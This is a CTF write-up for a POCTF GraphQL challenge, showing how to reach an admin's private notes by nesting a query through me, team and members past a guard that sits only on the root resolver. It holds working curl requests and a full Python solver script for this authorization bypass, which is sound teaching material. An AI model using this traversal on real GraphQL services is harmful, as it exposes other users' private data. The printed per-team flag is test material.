# The Shape of a Query - POCTF Writeup

**Challenge:** The Shape of a Query  
**Category:** Web  
**Wave:** 1  
**Points:** 97  
**Flag:** `POCTF{81.1751.56IAVPRP2ALUGMLF.AEOMLIZEQM7Z4JMZCV5UVQEV6Q}`  
**Platform:** POCTF (2026)  
**Writeup by:** zham  

---

## Description

The challenge is a Collaborative Research Portal that the author wrote himself. He is worried about one thing only, that researchers start meddling with each other's stuff. The portal is a GraphQL API with introspection left on, and every researcher has a private note field that is meant to stay private. The root query is guarded, but the nested fields that reach the same records are not.

## Hints

The name of the challenge is the hint. In GraphQL the client picks the shape of the query, so the shape is the attack surface. Introspection is on. Read the schema, look at the relationships, and see which fields carry a check and which do not.

## Background Knowledge

- GraphQL has one entry point, usually POST /graphql, and the client sends a query document that the server turns into a tree of field resolvers.
- A GraphQL query shape is the set of fields the client asks for. The same endpoint returns different data for different shapes, so a guard on one field says nothing about the others.
- A root query resolver like user(id) can be protected while the nested relationships it reaches are not, and the schema is a graph so there are many ways to arrive at the same object.
- The fix is a check on the sensitive field itself, for example privateNotes, and a check at the data layer, not just at the first field of the path.

## Solution

### Step 1: Exchange the session token

The challenge page hands out a dynamic team token in the shape SHAPE1.team_id.cid.nonce.timestamp.signature. It has to be exchanged on the application domain to get a session cookie. The response tells me the team id that the token was issued for, and that is 1751.

![Terminal session](assets/the-shape-of-a-query/session-1.png)

```bash
┌──(zham㉳kali)-[~/the-shape-of-a-query]
└─$ curl -s -i -X POST https://shape-of-query.pointeroverflowctf.com/session/exchange \
    -H 'Content-Type: application/json' \
    -d '{"token": "<REDACTED_TEAM_SESSION_TOKEN>"}'
HTTP/1.1 200 OK
Set-Cookie: session=eyJjaWQiOjgx...
{
  "ok": true,
  "team_id": 1751
}
```

### Step 2: Introspect the schema

Introspection is enabled, so I ask the endpoint to describe itself. The schema is small. The Query type has me and user(id). The User type has id, username, role, team and privateNotes. The Team type has id, name and members. That gives me a path from an object I am allowed to see to the admin user, through team and then members.

![Terminal session](assets/the-shape-of-a-query/session-2.png)

```bash
┌──(zham㉳kali)-[~/the-shape-of-a-query]
└─$ curl -s -X POST https://shape-of-query.pointeroverflowctf.com/graphql \
    -H 'Content-Type: application/json' \
    -b 'session=<SESSION_COOKIE>' \
    -d '{"query": "query IntrospectionQuery { __schema { queryType { name } types { name kind fields { name args { name type { name kind } } type { name kind ofType { name kind } } } } } }"}'
type Query {
  me: User
  user(id: ID!): User
}
type User {
  id: ID!
  username: String!
  role: String!
  team: Team
  privateNotes: String
}
type Team {
  id: ID!
  name: String!
  members: [User]!
}
```

### Step 3: Confirm the root query is blocked

Before I try anything clever I check the obvious path. Asking for the admin user directly returns a null user, so the root resolver has a check on it. My own record comes back fine, and my own private note says nothing worth reading. The check exists, so I need a path that does not go through the root resolver.

![Terminal session](assets/the-shape-of-a-query/session-3.png)

```bash
┌──(zham㉳kali)-[~/the-shape-of-a-query]
└─$ curl -s -X POST https://shape-of-query.pointeroverflowctf.com/graphql \
    -H 'Content-Type: application/json' \
    -b 'session=<SESSION_COOKIE>' \
    -d '{"query": "query { user(id: \"admin_1751\") { id username role privateNotes } }"}'
{
  "data": {
    "user": null
  }
}
└─$ curl -s -X POST https://shape-of-query.pointeroverflowctf.com/graphql \
    -H 'Content-Type: application/json' \
    -b 'session=<SESSION_COOKIE>' \
    -d '{"query": "query { me { id username role team { id name } privateNotes } }"}'
{
  "data": {
    "me": {
      "id": "user_1751",
      "username": "researcher_1751",
      "role": "MEMBER",
      "team": {
        "id": "team_1751",
        "name": "Research Team 1751"
      },
      "privateNotes": "Grocery list, personal reminders. Nothing worth reading."
    }
  }
}
```

### Step 4: Reshape the query and walk through team members

The guard sits on the root field only. The nested relationships are not guarded, and privateNotes has no check of its own. So I start at me, which is allowed, go down into team, then into members, and ask for privateNotes on each member. The engine resolves the peer admin_1751 user for me and prints its private note, which holds the flag. The root resolver is never called, so the check that blocked me earlier never fires.

![Terminal session](assets/the-shape-of-a-query/session-4.png)

```bash
┌──(zham㉳kali)-[~/the-shape-of-a-query]
└─$ curl -s -X POST https://shape-of-query.pointeroverflowctf.com/graphql \
    -H 'Content-Type: application/json' \
    -b 'session=<SESSION_COOKIE>' \
    -d '{"query": "query { me { id username team { id name members { id username role privateNotes } } } }"}'
{
  "data": {
    "me": {
      "id": "user_1751",
      "username": "researcher_1751",
      "team": {
        "id": "team_1751",
        "name": "Research Team 1751",
        "members": [
          {
            "id": "user_1751",
            "username": "researcher_1751",
            "role": "MEMBER",
            "privateNotes": "Grocery list, personal reminders. Nothing worth reading."
          },
          {
            "id": "admin_1751",
            "username": "admin_1751",
            "role": "ADMIN",
            "privateNotes": "POCTF{81.1751.56IAVPRP2ALUGMLF.AEOMLIZEQM7Z4JMZCV5UVQEV6Q}"
          }
        ]
      }
    }
  }
}
```

### Step 5: Submit

The flag came out of the admin's private note. I sent it to the platform submit endpoint and the platform answered Correct.

![Terminal session](assets/the-shape-of-a-query/session-5.png)

```bash
┌──(zham㉳kali)-[~/the-shape-of-a-query]
└─$ curl -s -X POST https://pointeroverflowctf.com/challenges/shape-of-query/submit \
    -H 'Content-Type: application/json' \
    -b 'session=<PLATFORM_SESSION_COOKIE>' \
    -d '{"flag": "POCTF{81.1751.56IAVPRP2ALUGMLF.AEOMLIZEQM7Z4JMZCV5UVQEV6Q}"}'
{
  "correct": true,
  "message": "Correct."
}
```

![The Shape of a Query](assets/the-shape-of-a-query/figure-1.png)

![The Shape of a Query](assets/the-shape-of-a-query/figure-2.png)

The Shape of a Query, attack flow

## Alternative Solve Methods

### Method 1: The Script (automated)

One script does the whole chain. It pulls the dynamic token off the platform page, exchanges it, sends the nested query, parses the flag out of the admin member and submits it. It uses the Python standard library only.

```bash
#!/usr/bin/env python3
"""
Pointer Overflow CTF 2026 - The Shape of a Query (Web 300 / Wave 1)
Direct Standalone Solver (Standard Library Only: urllib, json, re, http.cookiejar)
Vulnerability: GraphQL Broken Object Level Authorization (BOLA) via Nested Graph Traversal
Exploit Flow:
1. Fetch challenge page to extract dynamic session token bound to team.
2. Exchange token at /session/exchange to establish session.
3. Dispatch nested GraphQL query to extract admin's private notes across team membership.
4. Parse and submit the flag to verify resolution.
"""
import os
import urllib.request
import urllib.parse
import http.cookiejar
import json
import re
import ssl
PLATFORM_SESSION_COOKIE = os.environ.get("POCTF_SESSION", "")
CHALLENGE_URL = "https://pointeroverflowctf.com/challenges/shape-of-query/"
SUBMIT_URL = "https://pointeroverflowctf.com/challenges/shape-of-query/submit"
TARGET_BASE = "https://shape-of-query.pointeroverflowctf.com"
ctx = ssl.create_default_context()
def solve():
    print("[*] Pointer Overflow CTF 2026 - The Shape of a Query")
    # Setup opener with cookie jar
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(
        urllib.request.HTTPCookieProcessor(cj),
        urllib.request.HTTPSHandler(context=ctx)
    )
    opener.addheaders = [
        ('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'),
        ('Cookie', f'session={PLATFORM_SESSION_COOKIE}')
    ]
    # Step 1: Retrieve challenge page and extract token
    print(f"[*] Step 1: Fetching challenge briefing from {CHALLENGE_URL}...")
    req = urllib.request.Request(CHALLENGE_URL)
    with opener.open(req) as resp:
        page_html = resp.read().decode('utf-8', errors='ignore')
    token_match = re.search(r'SHAPE1\.[0-9]+\.[0-9]+\.[A-Z0-9]+\.[0-9]+\.[A-Z0-9]+', page_html)
    if not token_match:
        token_match = re.search(r'SHAPE1\.[a-zA-Z0-9_.-]+', page_html)
    if not token_match:
        raise RuntimeError("[-] Failed to extract session token from challenge page.")
    token = token_match.group(0)
    print(f"[+] Retrieved session token: {token}")
    # Step 2: Exchange token at /session/exchange
    print(f"[*] Step 2: Exchanging token at {TARGET_BASE}/session/exchange...")
    exchange_payload = json.dumps({"token": token}).encode('utf-8')
    req_ex = urllib.request.Request(
        f"{TARGET_BASE}/session/exchange",
        data=exchange_payload,
        headers={"Content-Type": "application/json"}
    )
    with opener.open(req_ex) as resp:
        ex_data = json.loads(resp.read().decode('utf-8'))
        print(f"[+] Exchange status: {ex_data}")
    # Step 3: Query GraphQL endpoint using nested graph traversal
    print(f"[*] Step 3: Traversing GraphQL schema to extract admin private notes...")
    gql_query = """
    query BOLAExploit {
      me {
        id
        username
        team {
          id
          name
          members {
            id
            username
            role
            privateNotes
          }
        }
      }
    }
    """
    gql_payload = json.dumps({"query": gql_query}).encode('utf-8')
    req_gql = urllib.request.Request(
        f"{TARGET_BASE}/graphql",
        data=gql_payload,
        headers={"Content-Type": "application/json"}
    )
    with opener.open(req_gql) as resp:
        gql_resp = json.loads(resp.read().decode('utf-8'))
    print("[+] GraphQL Response:")
    print(json.dumps(gql_resp, indent=2))
    # Step 4: Extract flag from response
    resp_text = json.dumps(gql_resp)
    flag_match = re.search(r'POCTF\{[A-Za-z0-9_.-]+\}', resp_text)
    if not flag_match:
        raise RuntimeError("[-] Flag not found in GraphQL response.")
    flag = flag_match.group(0)
    print(f"\n[+] Flag extracted: {flag}")
    # Step 5: Submit flag
    print(f"[*] Step 5: Submitting flag to {SUBMIT_URL}...")
    submit_payload = json.dumps({"flag": flag}).encode('utf-8')
    req_sub = urllib.request.Request(
        SUBMIT_URL,
        data=submit_payload,
        headers={"Content-Type": "application/json"}
    )
    with opener.open(req_sub) as resp:
        sub_resp = json.loads(resp.read().decode('utf-8'))
        print(f"[+] Submission response: {sub_resp}")
        if sub_resp.get("correct"):
            print("[SUCCESS] CHALLENGE SOLVED AND VERIFIED ON POCTF PLATFORM!")
        else:
            print(f"[!] Platform response: {sub_resp.get('message')}")
    return flag
if __name__ == "__main__":
    solve()
```

## What Happened Internally

Here is the step by step timeline of how the flag came out: 1. I read the challenge text and noticed the author only cares about one thing, that researchers should not read each other's stuff. 2. I exchanged the dynamic team token at the session endpoint and got a session cookie back with team_id 1751. 3. I sent an introspection query and the schema came back in full, including User.team, Team.members and User.privateNotes. 4. I tried the direct route first and asked for user(id: admin_1751), and it came back null, so the root resolver really is guarded. 5. My own record came back fine, and my own private note was harmless, so I needed a path that avoids the root resolver. 6. I reshaped the query to start at me, go down into team and then into members, and asked for privateNotes on every member. 7. The engine returned the peer admin_1751 user with role ADMIN and its private note, which held the flag. 8. I submitted the flag and the platform answered Correct.

## Tools Used

- curl for the token exchange, the introspection query, the nested query and the submit
- Python 3 standard library, urllib.request and http.cookiejar, for the automated version
- A regex over the GraphQL response JSON to pull the flag out of the admin member

## Key Takeaways

- The query shape is the attack surface. In GraphQL the client decides which fields run, so a guard on one field says nothing about the others.
- Authorization has to follow the data. A check on the root resolver does not protect the nested relationships that reach the same object.
- Put the check on the sensitive field. privateNotes needs its own resolver check, and the data layer should enforce ownership too.
- Always test the direct path before you go looking for a clever one. The null response told me exactly which resolver was guarded.
- Introspection left on hands the attacker the whole map. Turn it off in production and limit query depth as well.

## Flag

```bash
POCTF{81.1751.56IAVPRP2ALUGMLF.AEOMLIZEQM7Z4JMZCV5UVQEV6Q}
```

the published flag, team 1751, taken from the official writeup. the marker is minted per team, so our copy carries 2109 and the platform handed us that one when we submitted.
